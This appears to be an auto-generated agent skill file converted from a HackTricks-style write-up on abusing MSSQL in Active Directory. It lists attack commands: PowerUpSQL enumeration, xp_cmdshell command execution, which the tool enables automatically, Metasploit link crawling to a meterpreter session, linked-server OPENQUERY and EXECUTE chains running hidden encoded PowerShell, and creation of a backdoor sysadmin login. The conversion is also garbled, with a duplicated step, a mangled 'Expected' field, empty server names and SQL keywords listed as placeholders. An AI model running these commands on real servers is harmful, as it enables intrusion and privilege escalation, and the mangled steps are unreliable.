---
id: challenge-mssql-ad-abuse-961831
name: MSSQL AD Abuse
description: The powershell module PowerUpSQL is very useful in this case.
category: misc
triggers: [mssql ad abuse, general, unknown, mssql, abuse]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-da20e0eec0ef
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# MSSQL AD Abuse

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-da20e0eec0ef.json` (`TECH-82292CB598572F41`)
**Source validation:** `imported`

## When to use

- MSSQL AD Abuse
- general
- Unknown

## Steps

### 1. **MSSQL Enumeration / Discovery**

The powershell module PowerUpSQL is very useful in this case.

```bash
Import-Module .\PowerupSQL.psd1
```

### 2. MSSQL RCE

It might be also possible to execute commands inside the MSSQL host Check in the page mentioned in the following section how to do this manually.

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

### 3. Metasploit

You can easily check for trusted links using metasploit. Notice that metasploit will try to abuse only the openquery() function in MSSQL (so, if you can't execute command with openquery() you will need to try the EXECUTE method manually to execute commands, see more below.)

**Expected:** #Set username, password, windows auth (if using AD), IP... msf> use exploit/windows/mssql/mssql_linkcrawler [msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session

### 4. Execute queries in trustable link

Execute queries through the link (example: find more links in the new accessible instance): {% hint style="warning" %} Check where double and single quotes are used, it's important to use them that way. {% endhint %} You can continue these trusted links chain forever manually. If you cannot perform actions like exec xp_cmdshell from openquery() try with the EXECUTE method. Documented artifact: select * from openquery("dcorp-sql1", 'select * from master..sysservers')

### 5. Execute queries in trustable link (command 2)

Execute queries through the link (example: find more links in the new accessible instance): {% hint style="warning" %} Check where double and single quotes are used, it's important to use them that way. {% endhint %} You can continue these trusted links chain forever manually. If you cannot perform actions like exec xp_cmdshell from openquery() try with the EXECUTE method. Documented artifact: # First level RCE SELECT * FROM OPENQUERY("", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''') # Second level RCE SELECT * FROM OPENQUERY("", 'select * from openquery("", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')

### 6. Manual - EXECUTE

You can also abuse trusted links using EXECUTE:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## Placeholders to review

`EXECUTE`, `CREATE`, `LOGIN`, `WITH`, `PASSWORD`, `DOMINIO`, `SERVER1`, `SERVER2`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
